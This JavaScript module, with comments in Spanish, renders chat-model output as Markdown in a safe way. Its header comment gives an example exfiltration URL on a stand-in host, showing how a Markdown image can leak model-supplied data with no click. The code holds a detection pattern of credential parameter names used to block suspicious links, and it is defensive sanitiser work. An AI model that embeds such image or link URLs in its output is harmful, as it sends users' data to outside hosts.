/**
 * markdown.js — Render seguro de Markdown para el chat (F88).
 *
 * Política de renderizado:
 *  - Ninguna imagen remota se carga sola. Una imagen Markdown con la URL
 *    https://evil.test/leak?d=<datos> haría que la ventana pidiera esa URL sin
 *    ningún clic y entregara lo que el modelo hubiera puesto en la consulta
 *    (exfiltración por imágenes). Solo se permiten data:image/(png|jpeg|gif|webp)
 *    en base64, blob: y rutas /api/ de la propia app; el resto se sustituye por
 *    un texto inerte.
 *  - Los enlaces abren con rel="noopener noreferrer nofollow" y muestran la URL
 *    completa en `title`. Solo http(s), mailto, tel, ancla o ruta relativa.
 *  - Un enlace http(s) con parámetros largos o con nombres de parámetro propios de credenciales
 *    (token, key, secret, password…) puede llevar datos fuera: se degrada a texto SIN enlace activo
 *    mostrando la URL completa, para que la persona la vea y decida copiarla.
 *  - srcset, style, eventos y etiquetas activas no están permitidos.
 */
import { marked } from 'marked'
import DOMPurify from 'dompurify'
import { repairTables } from './tables.js'
import { protegerMatematicas, restaurarMatematicas } from './math.js'

// Saltos de línea como en GitHub, sin IDs en headers.
marked.setOptions({ breaks: true, gfm: true })

const IMG_PERMITIDA = /^(?:data:image\/(?:png|jpe?g|gif|webp);base64,|blob:|\/api\/)/i
const ENLACE_PERMITIDO = /^(?:https?:|mailto:|tel:|#|\/(?!\/))/i

// Umbrales de «enlace sospechoso de llevar datos» (AND-97).
export const ENLACE_MAX_CONSULTA = 120      // consulta + fragmento
export const ENLACE_MAX_VALOR = 48          // un solo valor de parámetro
const PARAM_SENSIBLE = /^(?:.*[_-])?(?:token|access[_-]?token|api[_-]?key|apikey|key|secret|password|passwd|pwd|auth|authorization|session|sid|cookie|bearer|credential|jwt|signature|sig)$/i

/** true si la URL http(s) podría estar sacando datos (consulta/fragmento largos, valor largo o nombre de parámetro sensible). */
export function enlaceSospechoso(href) {
  let u
  try { u = new URL(href) } catch { return false }
  if (u.protocol !== 'http:' && u.protocol !== 'https:') return false
  if (u.search.length + u.hash.length > ENLACE_MAX_CONSULTA) return true
  const claves = [...u.searchParams.entries(), ...new URLSearchParams(u.hash.replace(/^#/, '')).entries()]
  return claves.some(([k, v]) => v.length > ENLACE_MAX_VALOR || (PARAM_SENSIBLE.test(k) && v !== ''))
}

DOMPurify.addHook('afterSanitizeAttributes', (node) => {
  if (node.tagName === 'IMG') {
    const src = node.getAttribute('src') || ''
    if (!IMG_PERMITIDA.test(src)) {
      let host = ''
      try { host = new URL(src, 'http://invalido.local').hostname } catch { /* URL no válida */ }
      const span = node.ownerDocument.createElement('span')
      span.setAttribute('class', 'img-bloqueada')
      span.textContent = `🖼 imagen externa bloqueada (${host && host !== 'invalido.local' ? host : 'URL no válida'})`
      node.replaceWith(span)
    }
    return
  }
  if (node.tagName === 'A') {
    const href = node.getAttribute('href') || ''
    if (href && !ENLACE_PERMITIDO.test(href)) {
      node.removeAttribute('href')           // p. ej. data:image/... como enlace
      return
    }
    if (href && enlaceSospechoso(href)) {
      // Texto inerte: el texto del enlace y la URL completa visibles; ningún <a>, así que nada se pide ni se abre con un clic.
      const span = node.ownerDocument.createElement('span')
      span.setAttribute('class', 'enlace-bloqueado')
      span.setAttribute('data-bloqueado', 'enlace')
      span.textContent = `${node.textContent || ''} (${href})`
      node.replaceWith(span)
      return
    }
    node.setAttribute('rel', 'noopener noreferrer nofollow')
    node.setAttribute('target', '_blank')
    if (href) node.setAttribute('title', href)
  }
})

const OPCIONES = {
  ALLOWED_TAGS: [
    'p', 'br', 'hr', 'strong', 'em', 'del', 'code', 'pre', 'blockquote',
    'ul', 'ol', 'li', 'a', 'img', 'h1', 'h2', 'h3', 'h4', 'h5', 'h6',
    'table', 'thead', 'tbody', 'tr', 'th', 'td', 'span', 'div',
  ],
  // sin srcset, style ni eventos
  ALLOWED_ATTR: ['href', 'src', 'alt', 'title', 'class', 'target', 'rel'],
  // Esquemas seguros: bloquea javascript: y vbscript:. data: solo pasa para
  // imágenes en base64 (y el gancho lo vuelve a comprobar por etiqueta).
  ALLOWED_URI_REGEXP: /^(?:https?|mailto|tel|#|\/|data:image\/(?:png|jpe?g|gif|webp);base64,|blob:)/i,
}

// Editor de documentos (DocsEnv): el HTML lo genera docmodel.js (todo escapado), pero se sanea igualmente antes de innerHTML.
const OPCIONES_EDITOR = {
  ALLOWED_TAGS: ['p', 'br', 'b', 'i', 'strong', 'em', 'code', 'pre', 'ul', 'ol', 'li', 'h1', 'h2', 'h3', 'table', 'tbody', 'tr', 'th', 'td', 'div', 'span', 'figure', 'img', 'a'],
  ALLOWED_ATTR: ['href', 'title', 'src', 'alt', 'class', 'contenteditable', 'data-keep', 'data-check', 'data-checked', 'data-img', 'data-alt'],
  ALLOWED_URI_REGEXP: OPCIONES.ALLOWED_URI_REGEXP,
  ADD_URI_SAFE_ATTR: ['contenteditable'],      // su valor («false») no es una URI
}
export function sanitizeEditorHtml(html) {
  return DOMPurify.sanitize(String(html || ''), OPCIONES_EDITOR)
}

// Etiquetas de la barra de las tablas (las pone el componente con el idioma activo; el HTML de la barra es nuestro, no del modelo).
let ETQ = { md: 'Markdown', sheet: 'Spreadsheet', csv: 'CSV' }
export function setTableLabels(l) { ETQ = { ...ETQ, ...(l || {}) } }
const esc = (x) => String(x).replace(/&/g, '&amp;').replace(/"/g, '&quot;').replace(/</g, '&lt;')
const BARRA = () => '<div class="md-table-bar">'
  + `<button type="button" data-tact="md" title="${esc(ETQ.md)}" aria-label="${esc(ETQ.md)}">MD</button>`
  + `<button type="button" data-tact="sheet" title="${esc(ETQ.sheet)}" aria-label="${esc(ETQ.sheet)}">TSV</button>`
  + `<button type="button" data-tact="csv" title="${esc(ETQ.csv)}" aria-label="${esc(ETQ.csv)}">CSV</button></div>`

/** Envuelve cada tabla ya SANEADA: contenedor con desplazamiento propio + barra de acciones. */
function envolverTablas(html) {
  if (html.indexOf('<table') < 0) return html
  return html.replace(/<table(\s[^>]*)?>/g, (m) => `<div class="md-table">${BARRA()}<div class="md-table-scroll" tabindex="0" role="region" aria-label="table">${m}`)
             .replace(/<\/table>/g, '</table></div></div>')
}

// Caché LRU de resultados: el mismo texto se vuelve a renderizar al reabrir chats, virtualizar la lista o repintar mensajes ya cerrados.
// Solo se cachean textos de hasta 20 000 caracteres (los enormes no merecen la memoria) y como mucho 200 entradas.
const MD_CACHE = new Map()
const MD_CACHE_MAX = 200, MD_CACHE_MAX_LEN = 20000
export function _mdCacheSize() { return MD_CACHE.size }
export function renderMarkdown(text) {
  const key = typeof text === 'string' && text.length <= MD_CACHE_MAX_LEN ? text : null
  if (key !== null && MD_CACHE.has(key)) { const hit = MD_CACHE.get(key); MD_CACHE.delete(key); MD_CACHE.set(key, hit); return hit }
  try {
    const m = protegerMatematicas(text || '')
    const out = restaurarMatematicas(envolverTablas(DOMPurify.sanitize(marked.parse(repairTables(m.text)), OPCIONES)), m.items)
    if (key !== null) { MD_CACHE.set(key, out); if (MD_CACHE.size > MD_CACHE_MAX) MD_CACHE.delete(MD_CACHE.keys().next().value) }
    return out
  } catch {
    // Fallback ultra-seguro: texto plano escapado.
    return (text || '')
      .replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;')
      .replace(/\n/g, '<br>')
  }
}
